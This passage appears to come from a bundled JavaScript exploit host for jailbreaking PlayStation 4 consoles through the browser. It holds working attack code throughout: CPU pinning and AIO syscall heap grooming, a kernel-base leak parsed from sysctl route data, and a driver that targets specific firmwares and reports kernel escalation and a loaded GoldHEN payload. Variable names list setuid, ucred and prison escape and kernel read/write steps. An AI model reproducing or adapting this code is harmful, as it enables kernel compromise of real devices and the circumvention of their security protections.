      throw new Error("pin-read-mask failed rv=" + getRv + " errno=" + c.errno() + " cores=" + cores.length);
    }
    var core = cores[0];
    mask.u8.fill(0);
    putU32(mask, 0, 1 << core >>> 0);
    var setRv = c.sc(S2.cpuset_setaffinity, 3, 1, id64, 16, mask.addr).i32;
    mask.u8.fill(0);
    c.sc(S2.cpuset_getaffinity, 3, 1, id64, 16, mask.addr);
    var back = getU32(mask, 0);
    if (setRv !== 0 || back !== 1 << core >>> 0) {
      throw new Error("pin-set failed core=" + core + " rv=" + setRv + " back=0x" + back.toString(16));
    }
    STATE3.pinCore = core;
    STATE3.savedMask = saved;
    log2("FB1400-PIN", "core=" + core + " saved=0x" + saved.toString(16));
  }
  function restorePin() {
    if (STATE3.pinCore < 0) {
      return;
    }
    var c = context();
    var mask = allocBuffer(16);
    var id64 = new int64(4294967295, 4294967295);
    putU32(mask, 0, STATE3.savedMask >>> 0);
    var rv = c.sc(S2.cpuset_setaffinity, 3, 1, id64, 16, mask.addr).i32;
    log2("FB1400-PIN-RESTORED", "rv=" + rv + " mask=0x" + (STATE3.savedMask >>> 0).toString(16));
    STATE3.pinCore = -1;
  }
  function makeAioSet() {
    var set = {
      req: allocBuffer(5 * 40),
      submitStatus: allocBuffer(5 * 4),
      cancelStatus: allocBuffer(5 * 4),
      waitStatus: allocBuffer(5 * 4),
      pollStatus: allocBuffer(5 * 4),
      timeout: allocBuffer(8),
      deleteStatus: allocBuffer(5 * 4),
      savedIds: []
    };
    for (var i = 0; i < 5; i++) {
      putU32(set.req, i * 40 + 8, 0);
      putI32(set.req, i * 40 + 32, -1);
    }
    putU64(set.timeout, 0, 1e3);
    return set;
  }
  function cleanupWashIds(set) {
    var c = context();
    var saved = set.savedIds.length;
    var deleted = 0,
      failed2 = 0;
    for (var offset = 0; offset < saved; offset += 5) {
      var count = Math.min(5, saved - offset);
      set.submitStatus.u8.fill(0);
      set.deleteStatus.u8.fill(0);
      for (var i = 0; i < count; i++) putU32(set.submitStatus, i * 4, set.savedIds[offset + i]);
      var rv = c.sc(S2.aio_multi_delete, set.submitStatus.addr, count, set.deleteStatus.addr).i32;
      if (rv !== 0) {
        failed2 += count;
        continue;
      }
      for (var _i39 = 0; _i39 < count; _i39++) {
        if (getU32(set.deleteStatus, _i39 * 4) === 0) deleted++;else failed2++;
      }
    }
    log2("FB1400-AIO-CLEANUP", "saved=" + saved + " deleted=" + deleted + " failed=" + failed2);
    set.savedIds.length = 0;
    if (failed2) throw new Error("AIO ID cleanup incomplete");
  }
  function washText(result) {
    if (result.failAt < 0) {
      return "clean stuck=" + result.stuck;
    }
    var out = "op=" + result.failOp + " at=" + result.failAt;
    if (result.rc !== 0) {
      out += " rc=" + result.rc;
    }
    if (result.bad !== 0) {
      out += " res=0x" + (result.bad >>> 0).toString(16);
    }
    return out;
  }
  function wash(set, rounds) {
    var c = context();
    var failAt = -1;
    var failOp = "-";
    var rc = 0;
    var bad = 0;
    var stuck = 0;
    var done = 0;
    for (var iter = 0; iter < rounds; iter++) {
      set.submitStatus.u8.fill(0);
      var submitRv = c.sc(S2.aio_submit_cmd, 4097, set.req.addr, 5, 3, set.submitStatus.addr).i32;
      if (submitRv !== 0) {
        failAt = iter;
        failOp = "submit errno=" + c.errno();
        rc = submitRv;
        break;
      }
      var zeroId = false;
      for (var i = 0; i < 5; i++) {
        var id = getU32(set.submitStatus, i * 4);
        if (id === 0) {
          zeroId = true;
        } else set.savedIds.push(id);
      }
      if (zeroId) {
        failAt = iter;
        failOp = "zero-id";
        break;
      }
      set.waitStatus.u8.fill(0);
      c.sc(S2.aio_multi_wait, set.submitStatus.addr, 5, set.waitStatus.addr, 0, set.timeout.addr);
      var remaining = 0;
      for (var round = 0; round < 4; round++) {
        set.pollStatus.u8.fill(0);
        c.sc(S2.aio_multi_poll, set.submitStatus.addr, 5, set.pollStatus.addr);
        set.cancelStatus.u8.fill(0);
        c.sc(S2.aio_multi_cancel, set.submitStatus.addr, 5, set.cancelStatus.addr);
        remaining = 0;
        for (var _i40 = 0; _i40 < 5; _i40++) {
          var value = getI32(set.cancelStatus, _i40 * 4);
          if (value !== 0) {
            remaining++;
            bad = value;
          }
        }
        if (remaining === 0) {
          break;
        }
      }
      if (remaining !== 0) {
        stuck++;
      }
      done = iter + 1;
    }
    return {
      done: done,
      failAt: failAt,
      failOp: failOp,
      rc: rc,
      bad: bad,
      stuck: stuck
    };
  }
  function parseKbase(buffer2, length) {
    var offset = 0;
    var hits = 0;
    var base = BigInt("0");
    var conflict = false;
    if (length > buffer2.ab.byteLength) {
      length = buffer2.ab.byteLength;
    }
    if (!STATE3.dumpDone && length >= 16) {
      STATE3.dumpDone = true;
      var n = Math.min(length, 192);
      for (var r = 0; r * 16 < n; r++) {
        var hex2 = "";
        for (var i = r * 16; i < Math.min(r * 16 + 16, n); i++) hex2 += (buffer2.u8[i] & 255).toString(16).padStart(2, "0");
        log2("FB1400-DUMP", "off=0x" + (r * 16).toString(16) + " " + hex2);
      }
    }
    while (offset + 16 <= length) {
      var recordLength = buffer2.dv.getUint16(offset, true);
      if (recordLength < 16 || offset + recordLength > length) {
        break;
      }
      if ((buffer2.u8[offset + 3] & 255) === 4 && recordLength >= 40) {
        var low = getU32(buffer2, offset + 32);
        var high = getU32(buffer2, offset + 36);
        if (high === 4294967295 && low !== 0 && low !== 4294967295) {
          var qword = BigInt(high >>> 0) << BigInt("32") | BigInt(low >>> 0);
          if (leakCount < 8) {
            log2("FB1400-LEAK", "q" + leakCount + "=0x" + qword.toString(16).padStart(16, "0"));
            leakCount++;
          }
          var candidate = qword - BigInt(P2[12]);
          if ((candidate & BigInt("0x3fff")) === BigInt("0") && candidate >> BigInt("32") === BigInt("0xffffffff")) {
            if (hits === 0) {
              base = candidate;
            } else if (base !== candidate) {
              conflict = true;
            }
            hits++;
          }
        }
      }
      offset += recordLength;
    }
    if (hits > 0 && !conflict) {
      return base;
    }
    return BigInt("0");
  }
  function discoverKbase() {
    return _discoverKbase.apply(this, arguments);
  }
  function _discoverKbase() {
    _discoverKbase = _asyncToGenerator(_regenerator().m(function _callee19() {
      var c, mib, famArg, mibValues, i, len, out, routeRv, routeLen, e, round, aio, keepWashIds, segment, result, message, sysctlRv, used64, used, _kbase;
      return _regenerator().w(function (_context21) {
        while (1) switch (_context21.p = _context21.n) {
          case 0:
            c = context();
            log2("FB1400-STAGE2", "sysctl+wash+parse start");
            mib = allocBuffer(32);
            famArg = c.params && c.params.get ? parseInt(c.params.get("fam") || "", 10) : NaN;
            mibValues = [4, 17, 0, Number.isFinite(famArg) && famArg >= 0 ? famArg : 28, 1, 0];
            for (i = 0; i < mibValues.length; i++) {
              putI32(mib, i * 4, mibValues[i]);
            }
            len = allocBuffer(8);
            out = allocBuffer(32768);
            putU64(len, 0, 0);
            routeRv = c.sc(S2.sysctl, mib.addr, 6, 0, len.addr, 0, 0).i32;
            routeLen = getU64(len, 0);
            log2("FB1400-SYSCTL-ROUTE", "fam=" + mibValues[3] + " rv=" + routeRv + " len=" + routeLen);
            if (!(routeRv !== 0)) {
              _context21.n = 1;
              break;
            }
            e = typeof c.errno === "function" ? c.errno() : "n/a";
            throw new Error("route closed rv=" + routeRv + " errno=" + e);
          case 1:
            round = 1;
          case 2:
            if (!(round <= 5)) {
              _context21.n = 10;
              break;
            }
            log2("FB1400-ROUTE-ROUND", round + "/5");
            pinCpu();
            aio = makeAioSet();
            keepWashIds = false;
            _context21.p = 3;
            segment = 1;
          case 4:
            if (!(segment <= 12)) {
              _context21.n = 7;
              break;
            }
            log2("FB1400-WASH-SEGMENT", segment + "/12");
            result = wash(aio, 32);
            if (!(result.done !== 32 || result.failAt >= 0)) {
              _context21.n = 5;
              break;
            }
            message = "wash stalled " + washText(result);
            throw new Error(message);
          case 5:
            putU64(len, 0, 32768);
            sysctlRv = c.sc(S2.sysctl, mib.addr, 6, out.addr, len.addr, 0, 0).i32;
            used64 = getU64(len, 0);
            used = Math.min(used64, out.ab.byteLength);
            _kbase = parseKbase(out, used);
            log2("FB1400-SYSCTL-DATA", "seg=" + segment + " rv=" + sysctlRv + " used=" + used + " kbase=" + (_kbase ? "0x" + _kbase.toString(16).padStart(16, "0") : "none"));
            if (!_kbase) {
              _context21.n = 6;
              break;
            }
            keepWashIds = true;
            return _context21.a(2, _kbase);
          case 6:
            segment++;
            _context21.n = 4;
            break;
          case 7:
            _context21.p = 7;
            try {
              if (!keepWashIds) cleanupWashIds(aio);
            } finally {
              restorePin();
            }
            return _context21.f(7);
          case 8:
            if (!(round < 5)) {
              _context21.n = 9;
              break;
            }
            _context21.n = 9;
            return new Promise(function (r) {
              return setTimeout(r, 100);
            });
          case 9:
            round++;
            _context21.n = 2;
            break;
          case 10:
            return _context21.a(2, BigInt("0"));
        }
      }, _callee19, null, [[3,, 7, 8]]);
    }));
    return _discoverKbase.apply(this, arguments);
  }
  function _runFb(_x19) {
    return _runFb2.apply(this, arguments);
  }
  function _runFb2() {
    _runFb2 = _asyncToGenerator(_regenerator().m(function _callee20(ctx2) {
      var _kbase2, _t41;
      return _regenerator().w(function (_context22) {
        while (1) switch (_context22.p = _context22.n) {
          case 0:
            STATE3.context = ctx2;
            _context22.p = 1;
            log2("FB1400-PORT-START", "stage=2-complete-file");
            validateTables();
            logTables();
            syscallCheck();
            log2("FB1400-STAGE2", "starting kbase discovery");
            _context22.n = 2;
            return discoverKbase();
          case 2:
            _kbase2 = _context22.v;
            if (_kbase2) {
              _context22.n = 3;
              break;
            }
            throw new Error("kbase not found");
          case 3:
            STATE3.kbase = _kbase2;
            globalThis.__HX_KBASE = _kbase2;
            log2("FB1400-KBASE", "0x" + _kbase2.toString(16).padStart(16, "0"));
            log2("FB1400-MILESTONE2", "kbase discovery complete; stopping before socket spray/kernel writes");
            return _context22.a(2, false);
          case 4:
            _context22.p = 4;
            _t41 = _context22.v;
            log2("FB1400-PORT-FAIL", _t41 && _t41.message ? _t41.message : String(_t41));
            try {
              restorePin();
            } catch (restoreError) {
              log2("FB1400-PIN-RESTORE-THREW", restoreError && restoreError.message ? restoreError.message : String(restoreError));
            }
            return _context22.a(2, false);
        }
      }, _callee20, null, [[1, 4]]);
    }));
    return _runFb2.apply(this, arguments);
  }
  var T2, P2, S2, STATE3, leakCount;
  var init_fb_kbase = __esm({
    "src/fb_kbase.js": function src_fb_kbaseJs() {
      init_int64();
      init_fb_tables();
      T2 = FB1400_TABLES;
      P2 = T2.P;
      S2 = {
        getpid: 20,
        getuid: 24,
        read: 3,
        write: 4,
        open: 5,
        close: 6,
        munmap: 73,
        socket: 97,
        setsockopt: 105,
        getsockopt: 118,
        socketpair: 135,
        sysctl: 202,
        kqueue: 362,
        kevent: 363,
        mmap: 477,
        cpuset_getaffinity: 487,
        cpuset_setaffinity: 488,
        fstat: 189,
        jitshm_create: 533,
        aio_multi_delete: 662,
        aio_multi_wait: 663,
        aio_multi_poll: 664,
        aio_multi_cancel: 666,
        aio_submit_cmd: 669
      };
      STATE3 = {
        context: null,
        kbase: 0,
        pinCore: -1,
        savedMask: 0
      };
      leakCount = 0;
    }
  });
  var require_jb = __commonJS({
    "src/jb.js": function src_jbJs() {
      init_core();
      init_mem();
      init_int64();
      init_ps4_offsets();
      var outEl = document.getElementById("out");
      var stateEl = document.getElementById("state");
      var lines = [];
      var passCount = 0;
      var failCount = 0;
      var armedEver = false;
      var params = new URLSearchParams(location.search);
      (function () {
        var hxDefault = "0";
        try {
          var m = (navigator.userAgent || "").match(/PlayStation\s+4[\/ ](\d+)\.(\d+)/);
          if (m) {
            var key = m[1] + "." + parseInt(m[2], 16).toString(16).padStart(2, "0");
            if (false) hxDefault = "1";
          }
        } catch (e) {}
        var d = {
          hx1400: hxDefault,
          kv: "1",
          mem: "1",
          slots: "9100000",
          fam: "0",
          telemetry: "0",
          goldhen: "1",
          stage3: "1",
          stage4: "1",
          stage5: "1",
          stage6: "1",
          stage7: "1",
          stage8: "1",
          stage9: "1",
          stage10: "1"
        };
        for (var k in d) {
          if (!params.has(k)) params.set(k, d[k]);
        }
        try {
          history.replaceState(null, "", location.pathname);
        } catch (e) {}
      })();
      var RUN_ID = Date.now().toString(36) + "-" + Math.floor(Math.random() * 1048576).toString(16);
      var PROBE_MODE = params.get("probe") === "1";
      var STOP_BEFORE_DOUBLE = params.get("stop") === "beforedouble";
      var primitiveReady = false;
      function post(tag, detail) {
        var synchronous = arguments.length > 2 && arguments[2] !== undefined ? arguments[2] : false;
        if (params.get("telemetry") !== "1") {
          return;
        }
        if (params.get("hx1400") === "1" && !primitiveReady && !synchronous) {
          return;
        }
        try {
          var x = new XMLHttpRequest();
          x.open("POST", "/t", !synchronous);
          x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
          x.send("PS4-JB&run=" + encodeURIComponent(RUN_ID) + "&tag=" + encodeURIComponent(tag) + "&detail=" + encodeURIComponent(String(detail == null ? "" : detail)));
        } catch (e) {}
      }
      var VERBOSE = params.get("verbose") === "1";
      var PROSE = [/ -- /, /\.\s/, /;\s/, /,\s+(which|so|and that|because|since|as that)\s/, /\s+(because|rather than|instead of|so that|which is|which means|which the|so the)\s/, /\s+so\s+[a-z]/, /\s+\([a-z][^)]{40,}\)/];
      function terse(s) {
        if (VERBOSE || s == null) return s;
        s = String(s);
        var _iterator8 = _createForOfIteratorHelper(PROSE),
          _step8;
        try {
          for (_iterator8.s(); !(_step8 = _iterator8.n()).done;) {
            var re = _step8.value;
            var m = re.exec(s);
            if (m && m.index > 0) s = s.slice(0, m.index);
          }
        } catch (err) {
          _iterator8.e(err);
        } finally {
          _iterator8.f();
        }
        s = s.replace(/\s+$/, "");
        if (s.length > 140) s = s.slice(0, 140) + "...";
        return s;
      }
      var SHOW_LOG = params.get("log") === "1";
      var ramBox = document.getElementById("ramBox");
      function formatMB(bytes) {
        bytes = Number(bytes || 0);
        if (bytes <= 0) {
          return "0MB";
        }
        return (bytes / (1024 * 1024)).toFixed(2) + "MB";
      }
      function updateRamBox() {
        if (!ramBox) {
          return;
        }
        var heapText = "JS heap: N/A";
        try {
          if (performance && performance.memory) {
            var used = Number(performance.memory.usedJSHeapSize || 0);
            var limit = Number(performance.memory.jsHeapSizeLimit || 0);
            if (limit > 0) {
              var percent = used / limit * 100;
              heapText = "JS heap: " + percent.toFixed(1) + "% (" + formatMB(used) + "/" + formatMB(limit) + ")";
            } else {
              heapText = "JS heap: " + formatMB(used);
            }
          }
        } catch (ramError) {
          heapText = "JS heap: error";
        }
        var coreText = "core: N/A";
        try {
          var info = globalThis.__CORE_MEM_INFO;
          if (info) {
            coreText = "core: slots=" + info.slots + " drain=" + info.drainCount + "x" + formatMB(info.drainSize) + " est=" + formatMB(info.estimatedBytes) + " mem=" + info.memLevel;
          }
        } catch (coreError) {
          coreText = "core: error";
        }
        ramBox.textContent = heapText + " | " + coreText;
      }
      if (ramBox) {
        updateRamBox();
        setInterval(updateRamBox, 500);
      }
      if (SHOW_LOG && document.body) document.body.className = "log";
      function notify(title, body, kind, ms) {
        try {
          if (typeof window.__fbNotify === "function") window.__fbNotify(title, body, kind, ms);
        } catch (e) {}
      }
      function finishUI(ok, reason) {
        if (!document.body) return;
        if (ok) {
          notify("GoldHEN charg\xE9", "Noyau ouvert, payload en cours d'ex\xE9cution.", "ok", 8e3);
          try {
            if (typeof window.__fbProgress === "function") window.__fbProgress(100, "DONE");
          } catch (e) {}
          var m = document.getElementById("msg");
          if (m) m.textContent = "DONE";
          try {
            if (typeof window.__fbSetPayload === "function") window.__fbSetPayload(true);
          } catch (e) {}
          try {
            if (typeof window.__fbOnDone === "function") {
              window.__fbOnDone();
            } else {
              document.body.className = "done";
            }
          } catch (e) {
            document.body.className = "done";
          }
          try {
            var st = document.getElementById("status");
            if (st) st.style.display = "none";
          } catch (e) {}
        } else if (reason === "refuse") {
          document.body.className = "fail";
          try {
            var mr = document.getElementById("msg");
            if (mr) {
              mr.textContent = "NON PRIS EN CHARGE";
              mr.className = "bad";
            }
            var fr = document.getElementById("failMsg");
            if (fr) {
              fr.textContent = String(__fbLastFw) === "14.04" ? "FW 14.04 : aucun exploit public n'existe, ni userland ni noyau. Slopkit et Afterglow ont ete corriges par Sony dans cette revision. Aucune ecriture n'a ete faite sur la console. Il n'y a rien a corriger dans ce host : attends un exploit public, ou utilise une console en 13.52 / 14.00 / 14.02." : "Aucune ecriture n'a ete faite. Firmwares supportes : 13.52, 14.00, 14.02.";
              fr.style.display = "block";
            }
            var br = document.getElementById("run");
            if (br) {
              br.disabled = false;
            }
            if (typeof window.__fbShowRetry === "function") window.__fbShowRetry();
            var sr = document.getElementById("status");
            if (sr) {
              sr.textContent = "Non pris en charge";
              sr.style.display = "";
            }
          } catch (eR) {}
        } else {
          document.body.className = "fail";
          try {
            var mf = document.getElementById("msg");
            if (mf) {
              mf.textContent = "ECHEC";
              mf.className = "bad";
            }
            var stf = document.getElementById("status");
            if (stf) {
              stf.textContent = "Echec";
              stf.style.display = "";
            }
          } catch (eM) {}
          try {
            var f0 = document.getElementById("failMsg");
            if (f0) {
              f0.textContent = "La chaine s'est arretee avant le noyau. Eteins completement la console (pas de veille), rallume-la, puis relance ce lien. Si l'echec se repete, ouvre diag.html sur la console et envoie le rapport.";
              f0.style.display = "block";
            }
          } catch (eF) {}
          notify("Echec", "La chaine n'a pas atteint le noyau. Redemarre la console puis relance.", "bad", 12e3);
          try {
            if (typeof window.__fbResetProgress === "function") window.__fbResetProgress();
          } catch (e) {}
          try {
            var b = document.getElementById("run");
            if (b) b.disabled = false;
          } catch (e) {}
          try {
            if (typeof window.__fbShowRetry === "function") window.__fbShowRetry();
          } catch (e) {}
        }
      }
      function mark(tag, detail) {
        var synchronous = arguments.length > 2 && arguments[2] !== undefined ? arguments[2] : false;
        var raw = detail;
        detail = terse(detail);
        lines.push(tag + (detail == null || detail === "" ? "" : "  " + detail));
        if (lines.length > 600) {
          lines.splice(0, lines.length - 600);
        }
        if (SHOW_LOG && outEl) {
          outEl.textContent = lines.join("\n");
          outEl.scrollTop = outEl.scrollHeight;
        } else {
          try {
            var pct = 8;
            var label = "Preparing";
            var d = detail == null ? "" : String(detail);
            if (/PAIR|FW|OFFSET|BUILD|BASES/i.test(tag)) {
              pct = 30;
              label = "Preparing";
            }
            if (/^AFTERGLOW$/i.test(tag)) {
              pct = 40;
              label = "Jailbreaking";
            }
            if (/ATTEMPT-START|CORE|PRIMITIVE|ADDROF|AUTO-RETRY/i.test(tag)) {
              pct = 20;
              label = "Jailbreaking";
            }
            if (/KV-|KBASE|KERNEL|ROUTE/i.test(tag)) {
              pct = 55;
              label = "Jailbreaking";
            }
            if (/HEN|PAYLOAD|STAGE10|L-HEN|PATCH/i.test(tag)) {
              pct = 85;
              label = "Loading Kylian";
            }
            if (/DONE|PASS|SUCCESS|FINAL/i.test(tag)) {
              pct = 95;
              label = "Almost done";
            }
            if (/^AG$/i.test(tag)) {
              pct = 40;
              label = "Jailbreaking";
              if (/attempt|libc|gadget|probe|stubs|ps4 kernel exploit/i.test(d)) {
                pct = 42;
                label = "Jailbreaking";
              }
              if (/\[1\]|leak|anchor|kbase|kernel base/i.test(d)) {
                pct = 48;
                label = "Jailbreaking";
              }
              if (/\[2\]|\[3|spray|trigger|shot|probe fd/i.test(d)) {
                pct = 58;
                label = "Jailbreaking";
              }
              if (/\[4\]|\[5\]|\[6\]|mapping|widen|kernel patched|rwx is open/i.test(d)) {
                pct = 68;
                label = "Jailbreaking";
              }
              if (/\[rw\]|\[t\]|padding|handles|device table/i.test(d)) {
                pct = 74;
                label = "Jailbreaking";
              }
              if (/\[7\]|\[8\]|gate|kernel patches/i.test(d)) {
                pct = 78;
                label = "Jailbreaking";
              }
              if (/\[9\]|jailbroken, uid/i.test(d)) {
                pct = 82;
                label = "Loading Kylian";
              }
              if (/\[10\]|interface is live|handles defused|already open/i.test(d)) {
                pct = 85;
                label = "Loading Kylian";
              }
              if (/\[g\]|\[p\]|\[e\]|goldhen|payload|pthread|bytes at|enabler|trampoline/i.test(d)) {
                pct = 92;
                label = "Loading Kylian";
              }
              if (/payload loaded successfully/i.test(d)) {
                pct = 96;
                label = "Almost done";
              }
              if (/done -- jailbroken/i.test(d)) {
                pct = 98;
                label = "Almost done";
              }
            }
            if (/AFTERGLOW-SKIP/i.test(tag)) {
              pct = 100;
              label = "DONE";
            }
            if (typeof window.__fbProgress === "function") window.__fbProgress(pct, label);
          } catch (e) {}
        }
        post(tag, raw, synchronous);
      }
      function markSync(tag, detail) {
        mark(tag, detail, true);
      }
      function trace(tag, detail) {
        if (VERBOSE) mark(tag, detail);else post(tag, detail);
      }
      var __fbLastFw = "";
      function setStatusText(t) {
        try {
          var s = document.getElementById("status");
          if (s) {
            s.textContent = t;
            s.style.display = "";
          }
        } catch (e) {}
      }
      function state(t, c) {
        if (stateEl) {
          stateEl.textContent = t;
          stateEl.className = c || "";
        }
        try {
          if (typeof window.__fbProgress === "function") {
            var label = "Preparing";
            var pct = 35;
            var ts = t ? String(t) : "";
            if (/prim|webkit/i.test(ts)) {
              pct = 25;
              label = "Jailbreaking";
            }
            if (/afterglow/i.test(ts)) {
              pct = 40;
              label = "Jailbreaking";
            }
            if (/kernel/i.test(ts)) {
              pct = 55;
              label = "Jailbreaking";
            }
            if (/payload|hen|goldhen/i.test(ts)) {
              pct = 88;
              label = "Loading Kylian";
            }
            if (/already jailbroken/i.test(ts)) {
              pct = 100;
              label = "DONE";
            }
            window.__fbProgress(pct, label);
          }
        } catch (e) {}
      }
      function check(name, ok, detail) {
        if (ok) {
          passCount++;
          mark("PROOF-OK", name + (detail ? "  " + detail : ""));
        } else {
          failCount++;
          mark("PROOF-FAIL", name + (detail ? "  " + detail : ""));
        }
        return ok;
      }
      var SYS = {
        getpid: 20,
        getuid: 24,
        close: 6,
        socket: 97,
        socketpair: 135,
        getsockopt: 118,
        setsockopt: 105,
        mmap: 477,
        munmap: 73,
        thr_self: 432,
        getgroups: 79,
        getgid: 47,
        cpuset_getaffinity: 487,
        cpuset_setaffinity: 488,
        aio_multi_poll: 664,
        aio_multi_delete: 662,
        getegid: 43,
        aio_multi_wait: 663,
        aio_multi_cancel: 666,
        aio_submit_cmd: 669,
        write: 4,
        sysctl: 202,
        kill: 37,
        getppid: 39,
        kqueue: 362,
        kevent: 363,
        jitshm_create: 533
      };
      var JSVALUE_UNDEFINED = new int64(10, 4294967287);
      var keepAlive2 = [];
      var mainMf = null;
      var mainOrig = null;
      var mainArmed = false;
      var pinRestore = null;
      var jbRestoreHook = null;
      var allDone = false;
      var refused = false;
      var jailbroken = false;
      var kpatched = false;
      var payloadRunning = false;
      _asyncToGenerator(_regenerator().m(function _callee0() {
        var p, opened, closeFd, bufAddr, put, makeCtx, layout, callAddr, errno, dynsymLookup, bigRed, makeRpc, ptrish, setNode0, presetNode0Dec, armOnce, wnode, neutralise, fireOk, whoHasF, reapNow, runChain, simPattern, decodeByte, oracleAt, sweepAt, planSub, emitSub, multiFire, kernFile, planLow, _offsetsFor, key, off, off14, info, fwKey, NO_PUBLIC_EXPLOIT, SUPPORTED_FW, isPs4, why, PRIMITIVE_ONLY, PRIMITIVE_LOUD2, carrier3, pp, cell2, nativeFn2, webkitBase2, aligned2, primitiveOk, errorFn2, libkernelBase2, DO_JB, DO_PATCH, DO_PAYLOAD, SKIPJB, KEEP_JB, FB1400_MODE, AFTERGLOW_MODE, NEED_K, missing, KPATCH_FILE, PAYLOAD_FILE, __fbAgImport, __fbPayloadWarm, needPatch, needPl, retryArg, RETRY_MAX, RETRY_KEY, retryCount, clearRetry, retryBenign, PRIMITIVE_LOUD, entryEvents, entryCount, carrier2, cell, nativeFn, webkitBase, errorFn, libkernelBase, libkernelAdjust, aligned, G, GAD, gated, _i43, _GAD, _GAD$_i, nm, rva, pat, a, good, i, argGadget, stubAddr, seeded, numStr, num3, o, v2, need, scanned, _o, _v, _num, miss, rd42, B2, symHash, cstrAt, phoff, phentsize, phnum, dynV, k, ph, strV, symV, hashV, symEnt, _k12, tag, val, mountStub, mountNum, nbucket, h, idx, guard, sym, sv, strBuf, typeAb, dirAb, specAb, argsAb, mrv, merr, PB_SIZE, M, pivotObj, pivotCell, sc2, restartAdvised, adviseRestart, _adviseRestart, relaunchPayload, _relaunchPayload, mini, ok, need2, missing2, _i47, f, okFile, r, msg2, agOk, agRan, ag, agCtx, probed, hx, kn, kvb, kvOk, hxOk, pid, SETUID, _o2, _v2, suRv, uidNow, scratchAb, scratch, argAb, argAddr, argDv, lenAb, lenAddr, lenDv, IPPROTO_IPV62, IPV6_RTHDR2, AF_INET62, SOCK_DGRAM2, AF_UNIX, SOCK_STREAM2, numArg, NUM2, RTH_N, RTH_SIZE, RTH_LEN2, RTH_SEGLEFT, SCRATCH_PAGE, NODE0_DEC, SYS_MMAP, PROT_RW, MAP_PRIVATE, MAP_FIXED, MAP_ANON, NODE_SZ, N_LEAK, SPRAY, SPIN, CUT, CUT_MARGIN, bringWorker, _bringWorker, w1, w2, w1pid, w2pid, zoneOf, geomOk, mr, mgot, vs, tAb, tDv, RT, g1, s2, mAb, mU32, mU8, M_AD, OWNER_LO, OWNER_HI, lkAb, lkDv, lkAd, LX, LC, NBLOCK, bspAb, bspDv, bsp0, bsp1, brbAb, brqAb, brqDv, _k13, b, bidAb, CPU_LEVEL_WHICH, CPU_WHICH_TID, CPUSET_SZ, ID64, mskAb, mskDv, mskAd, affGot, savedMask, cores, _i48, coreArg, candidates, PINCORE, affSet, backMask, _iterator12, _step12, _c, otherCores, msk2Ab, msk2Dv, msk2Ad, aw, pinWorker, _pinWorker, OTHER, wpin, _i49, c, p1, p2, spAb, spDv, sp0, sp1, rbAb, rqAb, rqDv, _k14, _b, idAb2, idAd2, stAb2, stDv2, stAd2, toAb, toDv, toAd, TOWAIT, POOL, _i50, fd, pAb, pDv, pAd, N0DEC, SOL_SOCKET, SO_TYPE, n0dAb, n0dDv, n0dAd, armCount, waitMs, armTrace, REAP, REAPLEAK, PARK, LEAKRETRY, TRACEARM1, FAKEMISS, reapedGen, reapAt, lkNodes, lkNdv, lkNad, lkF64, NEXT_F64, STRIDE_F64, leakCurthread, _leakCurthread, CT1, rlc, rlp, rld, parkFail, prev, STEP_OFF, STEP_MAG, PAIR, TD_UCRED_OFF, CR_RUID_OFF, KA, KB, dumAb, dumDv, dumAd, DUM, snkAb, snkDv, snkAd, SNK, N0SINK, MAXN, nodeAb, nodeDv, nodeAd, lastFire, gfAb, gfDv, gfAd, glAb, glDv, glAd, firesArg, FIRES, fireIdx, X1, _i51, j, subA, dA, nA, pa, _j4, d, _j5, mA, kA, RED, dga, nDga, X2, W0, _i52, posA3, _j6, _d, _j7, _j8, totB, subB, dB, nB, pb, _j9, _d2, _j0, mB, R, UCRED, IDT, GATE_SZ, RVA_RSVD, STEPMAG, SWEEP, B, JOBS, NJ, NEED, lo, hi, q, _o3, anAb, anDv, anAd, _i53, _idx, _q, _o4, stepAd, probeAd, _k15, bad, _q2, J, obs, ones, edge, _k16, _f2, low, _d3, handlerLo, kbLo, KBASE, kbAligned, OID, O_NUM, O_VIS, O_RAN, KERN_FILE_NUM, ONUM_N, CAPS_B, CAPS_PR, CAPS_TARGET, CAPS_RESTORE, mf1, cb, on, bLo, bHi, setLo, setHi, capsWrote, capsSkip, capsPend, dN, fin2, allSet, IPV6_TCLASS, KF_MARK, kfSock, _tAb, _tDv, mibAb, mibDv, mibAd, KF_BYTES, kfAb, kfDv, kfAd, olAb, olDv, olAd, base0, curNum, pNum, _i54, _q3, after, got, capsLive, A_OID, A2_OID, B_OID, A_ARG1_CUR, A2_ARG1_CUR, B_ARG1, posA, posA2, planOk, _i55, _k17, _k18, kMib, kSysRead, kSysWrite, steer, kread32, kwrite32, read82, write82, kmAb, kmDv, kmAd, koAb, koDv, koAd, knAb, knDv, knAd, klAb, klDv, klAd, t1, t2, t2ok, _uidNow, t3, SCR4, o4, r4, b4, SCR8, o8, MAGIC8, r8, b8, t5ok, krwOk, kview, findStub, sameI64, kptr, NEG1, stSetuid, stGeteuid, stOpen, jbDone, kpDone, plDone, jbUcred, jbSaved, jbRestored, kpatchBlob, payloadBlob, SITES, _r, i2, _r2, P_UCRED, P_FD, TD_PROC, CR_UID, CR_RUID, CR_SVUID, CR_NGROUPS, CR_RGID, CR_PRISON, CR_SCECAPS1, CR_SCECAPS0, FD_RDIR, FD_JDIR, curproc, pFd, prison0, rootvn, srcOk, uidBefore, probePaths, before, _iterator13, _step13, pth, pab, pu8, _i56, _fd9, U, F, probeUid, uidNow2, euNow, suNow, rbUid, rbPrison, rbRdir, after2, escaped, _i57, _pth, _pab, _pu, _j1, _fd0, jitStub, kexecStub, jitFd, jitErr, KEXEC_MAP, mm, mapAddr, mapErr, mapOk, _o6, _lo, _hi, _k19, _k20, copied, _o7, sysent, gadget, SV, oNarg, oCall, oThr, gb, gadgetOk, sitesOk, _iterator14, _step14, _st, _b2, rc, armed, allEb, _iterator15, _step15, st, restored, sz, m, entry, mErr, entryOk, _o8, _lo2, _hi2, _k21, _k22, bad2, _o9, slot, fn, expect, thr, thrAddr, _rc, tdv, handle, TDU, _before, wasOk, _after, capsBack, mf3, ran2, xfData, xfFile, kfSeen, n, _i58, _o0, nodes, renew, _i59, _POOL, _fd1, drWbAb, drStAb, drStDv, drStAd, drBidAd, drGate, drGateSt, drGatePoll, _k23, _st2, drWr, drSpins, drDone, _k24, drSt, _k25, drDel, _n2, _iterator16, _step16, _fd10, _t13, _t14, _t15, _t16, _t17, _t18, _t19, _t20, _t21, _t22, _t23, _t24, _t25, _t26, _t27, _t28;
        return _regenerator().w(function (_context0) {
          while (1) switch (_context0.p = _context0.n) {
            case 0:
              p = null;
              opened = [];
              closeFd = null;
